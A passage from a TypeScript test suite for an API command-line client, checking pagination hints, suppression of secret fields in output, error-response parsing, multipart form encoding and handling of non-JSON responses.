  await execute(pagedDescriptor, { flags: {}, files: {} }, fields.ctx, { ...JSON_OUT, output: { ...JSON_OUT.output, fields: "id" } });
  assert.deepEqual(JSON.parse(fields.io.stdout.join("")), { data: [{ id: "j1" }], has_more: false, total_count: 1, meta: { request_id: "req-fixed-id" } });
  const jq = cursorPage(json);
  await execute(pagedDescriptor, { flags: {}, files: {} }, jq.ctx, { ...JSON_OUT, output: { ...JSON_OUT.output, jq: "." } });
  assert.deepEqual(JSON.parse(jq.io.stdout.join("")), json.data);
});

test("execute() names no next page for next_cursor on the last page or on an endpoint without --cursor", async () => {
  const noCursorParam: Descriptor = { ...pagedDescriptor, params: [] };
  const cases: [Descriptor, Record<string, unknown>][] = [
    [pagedDescriptor, { next_cursor: "n1", has_more: false }],
    [pagedDescriptor, { next_cursor: null, has_more: false }],
    [pagedDescriptor, { cursor: "n1", has_more: false }],
    [pagedDescriptor, { cursor: "n1", has_next_page: false }],
    [nextTokenDescriptor, { next: "n1", has_next_page: false }],
    [noCursorParam, { next_cursor: "n1", has_more: true }],
    [noCursorParam, { next: "n1" }],
  ];
  for (const [descriptor, siblings] of cases) {
    const { ctx, io } = cursorPage({ data: [], ...siblings });
    await execute(descriptor, { flags: {}, files: {} }, ctx, JSON_OUT);
    assert.deepEqual(io.stderr, [], JSON.stringify(siblings));
    assert.deepEqual(JSON.parse(io.stdout.join("")), { data: [], ...siblings, meta: { request_id: "req-fixed-id" } });
  }
});

test("execute() names --next on a list that pages with it", async () => {
  const { ctx, io } = cursorPage({ data: [], next: "tok", has_next_page: true });
  await execute(nextTokenDescriptor, { flags: {}, files: {} }, ctx, JSON_OUT);
  assert.deepEqual(io.stderr, ["next page: --next tok\n"]);
  assert.equal("page" in JSON.parse(io.stdout.join("")), false);
});

test("execute() keeps a page that is a number, and withholds a secret next to data", async () => {
  const { ctx, io } = cursorPage({ data: [], page: 2, signing_key: "sk_secret" });
  await execute(pagedDescriptor, { flags: {}, files: {} }, ctx, JSON_OUT);
  assert.deepEqual(JSON.parse(io.stdout.join("")), { data: [], page: 2, meta: { request_id: "req-fixed-id" } });
  assert.match(io.stderr.join(""), /signing_key is not printed/);
});

// ---------------- responses without a data wrapper ----------------
test("execute() prints the whole resource when an unwrapped response has a data field of its own", async () => {
  const bare: Descriptor = { ...logsGetDescriptor, bareResponse: true, responseFields: [{ name: "oid", type: "string", required: true }] };
  const run = async (descriptor: Descriptor, json: unknown) => {
    const { ctx, io } = cursorPage(json);
    await execute(descriptor, { flags: { request_id: "r1" }, files: {} }, ctx, JSON_OUT);
    return JSON.parse(io.stdout.join("")).data;
  };
  const resource = { oid: "c1", status: "active", data: { extra: 1 } };
  assert.deepEqual(await run(bare, resource), resource);
  // The service wraps the response although the documentation says it doesn't: unwrap it.
  assert.deepEqual(await run(bare, { data: { oid: "c1" } }), { oid: "c1" });
  assert.deepEqual(await run(logsGetDescriptor, resource), { extra: 1 });
});

// ---------------- error shapes ----------------
test("errorFromResponse finds the code and message in every shape the services answer", () => {
  const cases: [unknown, string, string][] = [
    [{ request: {}, errors: { code: "REPORT_NOT_FOUND", message: "No report" } }, "REPORT_NOT_FOUND", "No report"],
    [{ errors: { message: "Profile not found" } }, "http.404", "Profile not found"],
    [{ message: "File ID is incorrect", error: "Not Found", statusCode: 404 }, "http.404", "File ID is incorrect"],
    [{ code: "terms.NOT_FOUND", error: "Not found" }, "terms.NOT_FOUND", "Not found"],
    [{ code: "VALIDATION", errors: [{ property: "offset", messages: ["should not exist", "must be a number"] }] }, "http.404", "offset: should not exist; must be a number"],
    [{ statusCode: 400, error: "Bad Request", message: ["a is required", "b is required"] }, "http.404", "a is required; b is required"],
    [{ title: "Error 502: Bad gateway", detail: "The origin returned an invalid response", status: 502 }, "http.404", "The origin returned an invalid response"],
    [{ errors: [], error: { code: "X", message: "from error" } }, "X", "from error"],
    [{ error: { code: "X" }, message: "outer" }, "X", "outer"],
    ["<html></html>", "http.404", "Request failed with status 404"],
    [null, "http.404", "Request failed with status 404"],
    [{ errors: [null] }, "http.404", "Request failed with status 404"],
  ];
  for (const [json, code, message] of cases) {
    const error = errorFromResponse(404, json, "r");
    assert.deepEqual([error.code, error.message], [code, message], JSON.stringify(json));
  }
});

// ---------------- multipart: optional files, nested fields ----------------
const offboardDescriptor: Descriptor = {
  ...logsGetDescriptor,
  command: ["contracts", "offboard"],
  method: "POST",
  path: "/contracts/{request_id}/offboard",
  bodyKind: "multipart",
  supportsMultipart: true,
  bodyProps: [
    { name: "reason", type: "string", required: true },
    { name: "time_off", type: "object", required: false },
    { name: "notes", type: "array", required: false },
  ],
  fileFields: ["letter", "extra"],
  optionalFiles: ["extra"],
};
async function sentForm(descriptor: Descriptor, body: unknown, files: Record<string, string[]> = {}) {
  const { ctx, seen } = ctxWith(() => ({ status: 201, headers: {}, text: "", json: { data: { id: "o1" } } }));
  try {
    await execute(descriptor, { flags: { request_id: "c1" }, body, files }, ctx, JSON_OUT);
  } catch (error) {
    assert.equal(seen.length, 0, "nothing is sent on a usage error");
    throw error;
  }
  return [...(seen[0].body as unknown as FormData).entries()].map(([name, value]) => [name, typeof value === "string" ? value : value.name]);
}

test("execute() sends a multipart form without its optional file, and still asks for a required one", async () => {
  const letter = join(mkdtempSync(join(tmpdir(), "deel-form-")), "letter.pdf");
  writeFileSync(letter, "x");
  assert.deepEqual(await sentForm(offboardDescriptor, { reason: "r" }, { letter: [letter] }), [["reason", "r"], ["letter", "letter.pdf"]]);
  assert.deepEqual(await sentForm(offboardDescriptor, { reason: "r" }, { letter: [letter], extra: [letter] }), [["reason", "r"], ["letter", "letter.pdf"], ["extra", "letter.pdf"]]);
  await assert.rejects(sentForm(offboardDescriptor, { reason: "r" }, { extra: [letter] }), /Missing --file letter=/);
  await assert.rejects(sentForm({ ...offboardDescriptor, optionalFiles: undefined }, { reason: "r" }, { letter: [letter] }), /Missing --file extra=/);
  await assert.rejects(sentForm({ ...offboardDescriptor, optionalFiles: ["letter", "extra"] }, { reason: "r" }, { leter: [letter] }), /Unknown --file field "leter"/);
});

test("execute() sends objects and lists of a multipart form as nested fields", async () => {
  const noFiles = { ...offboardDescriptor, optionalFiles: ["letter", "extra"] };
  assert.deepEqual(await sentForm(noFiles, { reason: "r", time_off: { days: 2, paid: false, by: { year: 2026 } }, notes: ["a", { text: "b" }] }), [
    ["reason", "r"],
    ["time_off[days]", "2"],
    ["time_off[paid]", "false"],
    ["time_off[by][year]", "2026"],
    ["notes[0]", "a"],
    ["notes[1][text]", "b"],
  ]);
  for (const [body, what] of [[{ reason: "r", notes: [] }, /an empty list for notes/], [{ reason: "r", time_off: {} }, /an empty object for time_off/], [{ reason: "r", time_off: { days: null } }, /null for time_off\[days\]/]] as const) {
    await assert.rejects(sentForm(noFiles, body), what);
  }
});

// ---------------- responses that are not JSON ----------------
test("execute() returns a text response as data, and says so when the response is a binary file", async () => {
  const run = async (type: string | undefined, text: string, output: object = {}) => {
    const { ctx, io } = ctxWith(() => ({ status: 200, headers: (type ? { "content-type": type } : {}) as Record<string, string>, text, json: undefined }));
    await execute(logsGetDescriptor, { flags: { request_id: "r1" }, files: {} }, ctx, { ...JSON_OUT, output: { ...JSON_OUT.output, ...output } });
    return { out: io.stdout.join(""), err: io.stderr.join("") };
  };
  const csv = "name,net\nA,1\n";
  const report = await run("text/csv; charset=utf-8", csv);
  assert.equal(JSON.parse(report.out).data, csv);
  assert.equal(report.err, "");
  assert.equal((await run("text/csv", csv, { jq: ".", raw: true })).out, `${csv}\n`);
  const pdf = await run("application/pdf", "%PDF-1.7");
  assert.equal(JSON.parse(pdf.out).data, null);
  assert.match(pdf.err, /The response is not text \(application\/pdf\)/);
  const empty = await run(undefined, "");
  assert.deepEqual([JSON.parse(empty.out).data, empty.err], [null, ""]);
});
